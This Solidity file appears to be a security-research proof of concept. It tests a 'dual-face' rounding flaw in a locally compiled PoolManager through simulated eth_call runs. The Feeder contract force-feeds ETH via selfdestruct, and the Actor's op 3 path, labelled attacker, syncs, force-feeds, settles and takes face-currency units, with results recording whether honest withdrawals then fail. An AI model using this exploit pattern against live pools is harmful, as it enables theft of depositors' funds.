// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
// Arc dual-face rounding scenario. Run by eth_call with this contract's runtime code placed (state override)
// at a scratch address with a balance override. It deploys THIS checkout's PoolManager with CREATE, so the
// PoolManager under test is src/ as compiled here, not the deployed one. Nothing is sent on chain.
import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {Currency, CurrencyLibrary} from "../src/types/Currency.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {IERC20Minimal} from "../src/interfaces/external/IERC20Minimal.sol";

contract Feeder {
    // created and destroyed in the same transaction (EIP-6780): value reaches `to` with no CALL into it
    constructor(address payable to) payable {
        selfdestruct(to);
    }
}

contract Actor is IUnlockCallback {
    IPoolManager immutable pm;

    constructor(IPoolManager _pm) payable {
        pm = _pm;
    }

    receive() external payable {}

    function go(bytes calldata d) external returns (bytes memory) {
        return pm.unlock(d);
    }

    function unlockCallback(bytes calldata d) external returns (bytes memory) {
        require(msg.sender == address(pm));
        (uint8 op, address face, uint256 a, uint256 b) = abi.decode(d, (uint8, address, uint256, uint256));
        if (op == 1) {
            // honest: deposit a wei of native, hold it as an ERC-6909 claim on currency 0
            pm.settle{value: a}();
            pm.mint(address(this), 0, a);
        } else if (op == 2) {
            // honest: burn claim a and withdraw a wei native
            pm.burn(address(this), 0, a);
            pm.take(Currency.wrap(address(0)), address(this), a);
        } else if (op == 3) {
            // attacker: sync(face), force-feed a wei of native, settle, take b face units
            pm.sync(Currency.wrap(face));
            new Feeder{value: a}(payable(address(pm)));
            uint256 paid = pm.settle();
            pm.take(Currency.wrap(face), address(this), b);
            return abi.encode(paid);
        }
        return "";
    }
}

contract Scenario {
    // r: [0] PM native after honest deposit, [1] face.balanceOf(PM) after honest deposit, [2] N mod unit,
    // [3] wei force-fed, [4] attack succeeded, [5] face units credited by settle, [6] attacker native before,
    // [7] attacker native after, [8] PM native after attack, [9] honest full withdraw succeeded,
    // [10] honest claim balance after, [11] PM native at end
    function run(address face, uint256 unit, uint256 honestAmt, uint256 feedOverride)
        external
        returns (uint256[12] memory r)
    {
        PoolManager pm = new PoolManager(address(this));
        Actor h = new Actor{value: honestAmt}(pm);
        Actor x = new Actor{value: 10 * unit}(pm);
        h.go(abi.encode(uint8(1), face, honestAmt, uint256(0)));
        uint256 n = address(pm).balance;
        r[0] = n;
        r[1] = IERC20Minimal(face).balanceOf(address(pm));
        r[2] = n % unit;
        uint256 p = feedOverride != 0 ? feedOverride : unit - (n % unit);
        r[3] = p;
        r[6] = address(x).balance;
        try x.go(abi.encode(uint8(3), face, p, uint256(1))) returns (bytes memory ret) {
            r[4] = 1;
            r[5] = abi.decode(ret, (uint256));
        } catch {}
        r[7] = address(x).balance;
        r[8] = address(pm).balance;
        try h.go(abi.encode(uint8(2), face, honestAmt, uint256(0))) {
            r[9] = 1;
        } catch {}
        r[10] = pm.balanceOf(address(h), 0);
        r[11] = address(pm).balance;
    }
}

// Exposes CurrencyLibrary.balanceOfSelf / transfer exactly as the PoolManager compiles them, for the classifier rule.
contract CurrencyProbe {
    function bal(address c) external view returns (uint256) {
        return Currency.wrap(c).balanceOfSelf();
    }

    function xfer(address c, address to, uint256 amt) external {
        Currency.wrap(c).transfer(to, amt);
    }
}
